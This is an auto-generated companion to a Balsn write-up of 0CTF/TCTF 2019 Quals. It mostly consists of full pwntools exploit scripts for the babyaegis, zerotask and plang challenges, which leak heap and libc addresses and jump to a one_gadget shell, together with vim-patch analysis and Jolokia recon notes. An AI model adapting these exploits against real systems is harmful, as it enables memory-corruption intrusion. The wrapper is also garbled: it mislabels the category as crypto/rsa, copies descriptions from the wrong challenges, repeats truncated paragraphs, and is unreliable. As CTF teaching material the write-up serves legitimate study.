# 0CTF/TCTF 2019 Quals

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4650E19F7D84E442`
> Repository: balsn/ctf_writeup
> Original path: 20190323-0ctf_tctf2019quals/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190323-0ctf_tctf2019quals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20190323 0 CTF TCTF 2019 Quals
**Difficulty:** 

## Description

Race Condition to leak address Then create fake structure to jump to one_gadget

## Concept

It should be easy to find out that we can use negative indexes to overwrite other objects. And it's obvious that we can only modify the objects at lower address, which means we can only modify the earlier objects. But we cannot use this trick to leak information on heap, since we can only use negative index for assignment.

## Objective

Reproduce the documented solution for 0CTF/TCTF 2019 Quals and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- babyaegis
- babyaegis (command 2)
- babyaegis (command 3)
- If on a winters night a traveler

## Tools

python, pwntools, gdb, file, responder, pycryptodome, sage

## Phases

### analysis: babyaegis

UAF but ASAN block heap overflow but ASAN block secret have a write "\x00" arbitrary ASAN check value at 0xc047fff8000 , ASAN heap 0x602000000000 (no ASLR) allocate 0x10 size, the buffer will be at 0x602000000000 write "\x00" at 0xc047fff8004 to overflow the ASAN chunk header. I found overwrite chunk header, we can UAF ID 0 ID 2 0x0000602000000010 buf_ptr ID 0 0x0000602000000030 buf_ptr but 0x602000000030 is ID 2 data buffer show ID 0 to leak code address using update & show to achieve arbitrary

```python
add(0x10,"F"*0x8,100)
add(0x10,"F"*0x8,100)
for i in xrange(0x8):
  update(0,"C"*(0x9+i),100)
secret(0xc047fff8004)

for i in xrange(0x8,0xd):
  update(0,"C"*(0x9+i),100)
update(0,"A"*0xe + p64(0xffff000000024141),0x023000001003ffff)
remove(0)
add(0x10,p64(0x602000000018),0)
```

**Expected:** show ID 0 to leak code address using update & show to achieve arbitrary read and write.

### analysis: babyaegis (command 2)

UAF but ASAN block heap overflow but ASAN block secret have a write "\x00" arbitrary ASAN check value at 0xc047fff8000 , ASAN heap 0x602000000000 (no ASLR) allocate 0x10 size, the buffer will be at 0x602000000000 write "\x00" at 0xc047fff8004 to overflow the ASAN chunk header. I found overwrite chunk header, we can UAF ID 0 ID 2 0x0000602000000010 buf_ptr ID 0 0x0000602000000030 buf_ptr but 0x602000000030 is ID 2 data buffer show ID 0 to leak code address using update & show to achieve arbitrary

Documented artifact:
0x602000000000: 0x02ffffff00000002      0x6480000120000010
0x602000000010: 0x0000602000000030      0x0000558ca42d8ab0
0x602000000020: 0x02ffffff00000002      0x0700000120000010
0x602000000030:[0x0000602000000018]     0xbe00000000000000
0x602000000040: 0x02ffffff00000002      0x0700000120000010
0x602000000050: 0x6446464646464646      0xbe00000000000000
0x602000000060: 0x02ffffff00000002      0x6480000120000010
0x602000000070: 0x0000602000000050      0x0000558ca42d8ab0

**Expected:** show ID 0 to leak code address using update & show to achieve arbitrary read and write.

### analysis: babyaegis (command 3)

UAF but ASAN block heap overflow but ASAN block secret have a write "\x00" arbitrary ASAN check value at 0xc047fff8000 , ASAN heap 0x602000000000 (no ASLR) allocate 0x10 size, the buffer will be at 0x602000000000 write "\x00" at 0xc047fff8004 to overflow the ASAN chunk header. I found overwrite chunk header, we can UAF ID 0 ID 2 0x0000602000000010 buf_ptr ID 0 0x0000602000000030 buf_ptr but 0x602000000030 is ID 2 data buffer show ID 0 to leak code address using update & show to achieve arbitrary

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import sys
import time
import random
host = '{target_ip}'
port = 6666

binary = "./aegis"
context.binary = binary
elf = ELF(binary)
try:
  libc = ELF("./libc.so.6")
  log.success("libc load success")
  system_off = libc.symbols.system
  log.success("system_off = "+hex(system_off))
except:
  log.failure("libc not found !")

def add(size, content, iid):
  r.recvuntil(": ")
  r.sendline("1")
  r.recvuntil(": ")
  r.sendline(str(size))
  r.recvuntil(": ")
  r.send(content)
  r.recvuntil(": ")
  r.sendline(str(iid))
  pass

def update(index,content,iid):
  r.recvuntil(": ")
  r.sendline("3")
  r.recvuntil(": ")
  r.sendline(str(index))
  r.recvuntil(": ")
  r.send(content)
  r.recvuntil(": ")
  r.sendline(str(iid))
  pass

def remove(index):
  r.recvuntil(": ")
  r.sendline("4")
  r.recvuntil(":")
  r.sendline(str(index))
  pass

def show(index,start,end):
  r.recvuntil(": ")
  r.sendline("2")
  r.recvuntil(": ")
  r.sendline(str(index))
  pass
  r.recvuntil(start)
  data = r.recvuntil(end)[:-len(end)]
  return data

def secret(address):
  r.recvuntil(": ")
  r.sendline("666")
  r.recvuntil(": ")
  r.sendline(str(address))

if len(sys.argv) == 1:
  pass
  r = process([binary, "0"], env={"LD_LIBRARY_PATH":"."})

else:
  r = remote(host ,port)

if __name__ == '__main__':
  add(0x10,"F"*0x8,100)
  add(0x10,"F"*0x8,100)
  for i in xrange(0x8):
    update(0,"C"*(0x9+i),100)
  secret(0xc047fff8004)
  
  for i in xrange(0x8,0xd):
    update(0,"C"*(0x9+i),100)
  update(0,"A"*0xe + p64(0xffff000000024141),0x023000001003ffff)
  remove(0)
  add(0x10,p64(0x602000000018),0)
  code = u64(show(0,"Content: ","\nID").ljust(8,"\x00")) - 0x114ab0
  print("code = {}".format(hex(code)))

  update(2,"AA",0xffffffffffffffff)
  update(2,p64(code+0x347E28) + p64(code+0x114ab0)[:2] , (code+0x114ab0)>>8)

  libc.address = u64(show(0,"Content: ","\nID").ljust(8,"\x00")) - libc.symbols['puts']
  print("libc.address = {}".format(hex(libc.address)))

  update(2,p64(libc.address+0x03EE098)[:-1], ((code+0x114ab0) << 16))

  stack = u64(show(0,"Content: ","\nID").ljust(8,"\x00"))
  print("stack = {}".format(hex(stack)))
  if len(sys.argv) == 1:
    read_until_nl_or_max_retaddr = stack - 0x158 # local
  else:
    read_until_nl_or_max_retaddr = stack - 0x150 # remote
  update(2,p64(read_until_nl_or_max_retaddr)[:-1], ((code+0x114ab0) << 16))
  sleep(0.01)
  r.sendline("3")
  sleep(0.01)
  r.sendline("0")
  sleep(0.01)
  magic = libc.address + 0x4f322
  r.send(p64(libc.symbols['gets'])[:-1])
  r.sendline("AA" + p64(magic) + "\x00"*0x50)
  sleep(0.01)
  r.sendline("ls")

  r.interactive()
```

**Expected:** show ID 0 to leak code address using update & show to achieve arbitrary read and write.

### analysis: If on a winters night a traveler

Given a patch file and a vim binary, we're asked to exploit a patched vim. After we check the patch file, we noticed that a new encryption method perm was added to the vim binary. We then implemented a tiny fuzzer, fuzz the binary and got a crash immediately. By analyzing the crash, we found that the following code in crypt_perm_decode() is flawed: To exploit the service, we: 1. Use the vulnerability to overwrite the ps->buffer pointer and change it to free@got.plt - 9 2. Overwrite ps->cur_idx (

```c
while (i cur_idx orig_size)
    {
        to[ps->cur_idx+4] = from[i]; 
        i++;
    }
    ps->cur_idx = (ps->cur_idx + ps->step) % ps->size;
}
```

### analysis: If on a winters night a traveler (command 2)

Given a patch file and a vim binary, we're asked to exploit a patched vim. After we check the patch file, we noticed that a new encryption method perm was added to the vim binary. We then implemented a tiny fuzzer, fuzz the binary and got a crash immediately. By analyzing the crash, we found that the following code in crypt_perm_decode() is flawed: To exploit the service, we: 1. Use the vulnerability to overwrite the ps->buffer pointer and change it to free@got.plt - 9 2. Overwrite ps->cur_idx (

```c
for (i = 0; i shift; ++i)
    ps->buffer[i] = to[i+4];
```

### analysis: If on a winters night a traveler (command 3)

Given a patch file and a vim binary, we're asked to exploit a patched vim. After we check the patch file, we noticed that a new encryption method perm was added to the vim binary. We then implemented a tiny fuzzer, fuzz the binary and got a crash immediately. By analyzing the crash, we found that the following code in crypt_perm_decode() is flawed: To exploit the service, we: 1. Use the vulnerability to overwrite the ps->buffer pointer and change it to free@got.plt - 9 2. Overwrite ps->cur_idx (

Documented artifact:
mov r8d, 0
mov rcx, rax
lea rdx, aC_2 ; "-c"
lea rsi, arg ; "sh"
lea rdi, path ; "/bin/sh"
mov eax, 0
call _execl

### analysis: zerotask

Race Condition to leak address Then create fake structure to jump to one_gadget

```python
from pwn import *
context.arch = "amd64"

#r = process(["./task"])
r = remote("{target_ip}", 10001)
from Crypto.Cipher import AES

IV = "a"*0x10

def aes_encrypt(data, key):
    cryptor = AES.new(key, AES.MODE_CBC, IV)
    return cryptor.encrypt(data)

def aes_decrypt(data, key):
    cryptor = AES.new(key, AES.MODE_CBC, IV)
    return cryptor.decrypt(data)

def add(idx,Type,key,iv,size,data):
        payload = flat("1".ljust(8,'\x00'),str(idx).ljust(8,'\x00'),
                    str(Type).ljust(8,'\x00'),key,iv,
                    str(size).ljust(8,'\x00'),data)
        global gogo
        if gogo:
            r.send(payload)
        else:
            r.sendafter("Choice:",payload)

def go(idx):
	r.sendlineafter(":","3")
	r.sendlineafter(":",str(idx))

def remove(idx):
	r.sendlineafter(":","2")
	r.sendlineafter(":",str(idx)) 

gogo = False

add(0,1,"a"*0x20,"a"*0x10,0x70,"a"*0x70)
add(1,1,"a"*0x20,"a"*0x10,0x70,"a"*0x70)
add(2,1,"a"*0x20,"a"*0x10,0x70,"a"*0x70)
remove(2)
go(0)
remove(0)
remove(1)
add(3,1,"a"*0x20,"a"*0x10,0x1,"a"*0x1)
add(4,1,"a"*0x20,"a"*0x10,0x1,"a"*0x1)
r.recvuntil("Ciphertext:")
r.recvline()
x = r.recvline()[:-1].split()
ans = ""
for xx in x:
    ans+= chr(int(xx,16))
data = aes_decrypt(ans,"a"*0x20)[:8]
heap = u64(data)
print hex(heap)

gogo = True
add(5,1,"a"*0x20,"a"*0x10,0x70,"a"*0x70)
gogo = False
add(6,1,"a"*0x20,"a"*0x10,0x10,"a"*0x10)
go(5)
remove(5)
remove(6)

fake = flat( heap+0x720,0x70,p32(1),"a"*0x30+p32(0),0,0,heap+0x420)
add(7,1,"a"*0x20,"a"*0x10,0x70,fake.ljust(0x70,"\x00"))
add(8,1,"a"*0x20,"a"*0x10,0x500,"a"*0x500)
add(9,1,"a"*0x20,"a"*0x10,0x10,"a"*0x10)
remove(8)

r.recvuntil("Ciphertext:")
r.recvline()
x = r.recvline()[:-1].split()
ans = ""
for xx in x:
        ans+= chr(int(xx,16))
data = aes_decrypt(ans,"a"*0x20)[:8]
libc = u64(data)-0x3ebca0
print hex(libc)

gogo = True
add(5,1,"a"*0x20,"a"*0x10,0x70,"a"*0x70)
gogo = False
add(6,1,"a"*0x20,"a"*0x10,0x10,"a"*0x10)
add(7,1,"a"*0x20,"a"*0x10,0x100,p64(heap+0xf10)+p64(0)+p64(0)*4+p64(libc+0x10a38c)+"/bin/sh\x00"+p64(0)*0x18)
go(5)
remove(5)
remove(6)
fake = flat( heap+0xf38,0x70,p32(1),"a"*0x30+p32(0),0,0,heap+0xf00)
add(7,1,"a"*0x20,"a"*0x10,0x70,fake.ljust(0x70,"\x00"))

import time
time.sleep(2)
r.interactive()
```

### analysis: Vulnerability

It should be easy to find out that we can use negative indexes to overwrite other objects. And it's obvious that we can only modify the objects at lower address, which means we can only modify the earlier objects. But we cannot use this trick to leak information on heap, since we can only use negative index for assignment.

Documented artifact:
var a = "This is a PoC!"
System.print(a)
var b = [1, 0x123, 3, 7 , 8]
var c = [75, 0x123, 3, 7 , 20]
c[-0x36]=1234
System.print(b)

> > This is a PoC!
> > > > [1234,291,3,7,8]

### analysis: Leak

Then I found that we can modify the length of string object. Therefore, we can leverage modified string object to leak heap address. Here is a limitation of this trick, we can only leak information at higher address. However there is no libc address at higher address on heap. Fortunately, I found some native objects and libc address at lower address on heap. Since plang implement toString for every native class, we can modify these string objects to leak libc address as well as text address.

Documented artifact:
var a = "This is a Po"
System.print(a)
var b = [1, 0x123, 3, 7 , 8]
var c = [75, 0x123, 3, 7 , 0,40]
c[-0xe0]=1 # This actually change the length of a into 0x3ff0000000000000
System.print(c[0])
System.print(a[0x30]+a[0x31]+a[0x32]+a[0x33]+a[0x34]+a[0x35]+a[0x36]+a[0x37]) # leak heap address

### analysis: Leak (command 2)

Then I found that we can modify the length of string object. Therefore, we can leverage modified string object to leak heap address. Here is a limitation of this trick, we can only leak information at higher address. However there is no libc address at higher address on heap. Fortunately, I found some native objects and libc address at lower address on heap. Since plang implement toString for every native class, we can modify these string objects to leak libc address as well as text address.

Documented artifact:
var a = "This is a Po"
System.print(a)
var b = [1, 0x123, 3, 7 , 8]
var c = [75, 0x123, 3, 7 , 0,40]
c[-0xe0]=1
c[-0xeaa]=1
System.print(c[0])
System.print(a[0x30]+a[0x31]+a[0x32]+a[0x33]+a[0x34]+a[0x35]+a[0x36]+a[0x37])
var lib=Num.toString
System.print(lib[0x18]+lib[0x19]+lib[0x1a]+lib[0x1b]+lib[0x1c]+lib[0x1d]) # leak libc address
System.print(lib[0xd378]+lib[0xd379]+lib[0xd37a]+lib[0xd37b]+lib[0xd37c]+lib[0xd37d]) # leak text address

### exploitation: exploit

At the end, I found a function address at 0x21E050. Since I have all the address I need, I can easily overwrite the function address with one gadget and get the shell. By the way, you have to encode the one gadget address in double format, because all the number in the array are in double format exploit script:

```python
from pwn import *
import struct
#r=process("./plang")
r=remote("{target_ip}", 6666)

payload='''var a = "This is a Po"
System.print(a)
var b = [1, 0x123, 3, 7 , 8]
var c = [75, 0x123, 3, 7 , 0,40]
c[-0xe0]=1
c[-0xeaa]=1
System.print(c[0])
System.print(a[0x30]+a[0x31]+a[0x32]+a[0x33]+a[0x34]+a[0x35]+a[0x36]+a[0x37])
var lib=Num.toString
System.print(lib[0x18]+lib[0x19]+lib[0x1a]+lib[0x1b]+lib[0x1c]+lib[0x1d])
System.print(lib[0xd378]+lib[0xd379]+lib[0xd37a]+lib[0xd37b]+lib[0xd37c]+lib[0xd37d])
'''
# use payload to leak the addresses of heap, libc, text
r.sendline(payload)
r.recvuntil("75")
r.recvline()
r.recvuntil("> ")

k=r.recvline()[:-1]
heap=u64(k+"\x00\x00")-0xd710
print "heap:"+hex(heap)

r.recvuntil("> > ")
k=r.recvline()[:-1]
lib=u64(k+"\x00\x00")-0x3ebd20
print "lib:"+hex(lib)

r.recvuntil("> ")
k=r.recvline()[:-1]
text=u64(k+"\x00\x00")-0x11504
print "text:"+hex(text)

offset=0x16160+heap-text-0x21E050
print "offset:"+hex(offset)
print "function pointer:"+hex(text+0x21E050)
onegadget=lib+(0x4f322)
print "onegadget:"+hex(onegadget)

vv="%.330f" % struct.unpack("d",p64(onegadget))[0] #encode one gadget address

r.sendline("c["+"-"+str(offset/16)+"]="+vv)
r.sendline("var whatever=1") # trigger one gadget
r.sendline("cat flag") #<REDACTED_FLAG>
r.interactive()
```

### analysis: Ghost Pepper

The server is running java-based web server jetty, deployed in Apache Karaf. The landing page is protected by HTTP Basic authentication. The default credential is karaf/karaf according to the doc. The realm also indicates it's based on karaf. Then we have no idea what to do next. I asked admin if scanning is allowed in this challenge. Surprisingly it's yes, and the admin also (accidentally?) posted a link http://{target_ip}:31337/jolokia/. Jolokia is a JMX-HTTP bridge used to access JMX MBean

```bash
java.util.logging
org.eclipse.jetty.server.session
org.ops4j.pax.web.service.jetty.internal
org.eclipse.jetty.jmx
osgi.compendium
java.nio
org.apache.karaf
JMImplementation
org.eclipse.jetty.util.thread
java.lang
com.sun.management
jmx4perl
connector
sun.nio.ch
org.eclipse.jetty.server
org.apache.aries.blueprint
org.eclipse.jetty.io
osgi.core
jolokia
```

**Expected:** name=root,type=http
{'Servlets': {'rw': False, 'type': 'javax.management.openmbean.TabularData', 'desc': 'Attribute exposed for management'}}
name=root,type=config
['getProperty', 'install', 'setProperty', 'update', 'create', 'createFactoryConfiguration', 'listProperties', 'delete', 'appendProperty', 'deleteProperty']
name=root,type=bundle
['getStartLevel', 'resolve', 'stop', 'uninstall', 'install', 'restart', 'start', 'update', 'refresh', 'setStartLevel', 'getStatus', 'getDiag']
frameworkUUID=d3e4dc5b-876c-4e71-a679-6da5d6fd588d,type=RegionDigraph
['getRegion']
name=root,type=log
['getLevel', 'setLevel']
name=root,type=service
['getServices']
name=root,type=feature
['addRepository', 'installFeature', 'refreshRepository', 'uninstallFeature', 'infoFeature', 'removeRepository']
frameworkUUID=d3e4dc5b-876c-4e71-a679-6da5d6fd588d,name=root,type=Region
{'BundleIds': {'rw': False, 'type': '[J', 'desc': 'BundleIds'}, 'Dependencies': {'rw': False, 'type': '[Ljavax.management.ObjectName;', 'des

## Failed Approaches / Negative Results

- jetty 9.3.24 CVE: Unfortunately most of the Jetty CVEs are fixed in 9.3.24.
- Karaf CVE and the zip-slip CVE: but we have to deploy our application first!
- Karaf webconsole: The default port 8081 is not opened. I think the webconsole is not enabled.
- Download WEB-INF/web.xml: Jetty protects the path pretty well. I tried to fuzz it but failed. It also considers the URL parameters like /foo;bar=b/bazz. It's very robust.
- pfb file format: pfb means PostScript Type 1 font program. However PostScript Type 3 supports more powerful functions. I don't think we can exploit ghostscript with this one.
- Search all php function that invokes execve: Someone has already done this......please refer to this article.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190323-0ctf_tctf2019quals/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190323-0ctf_tctf2019quals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
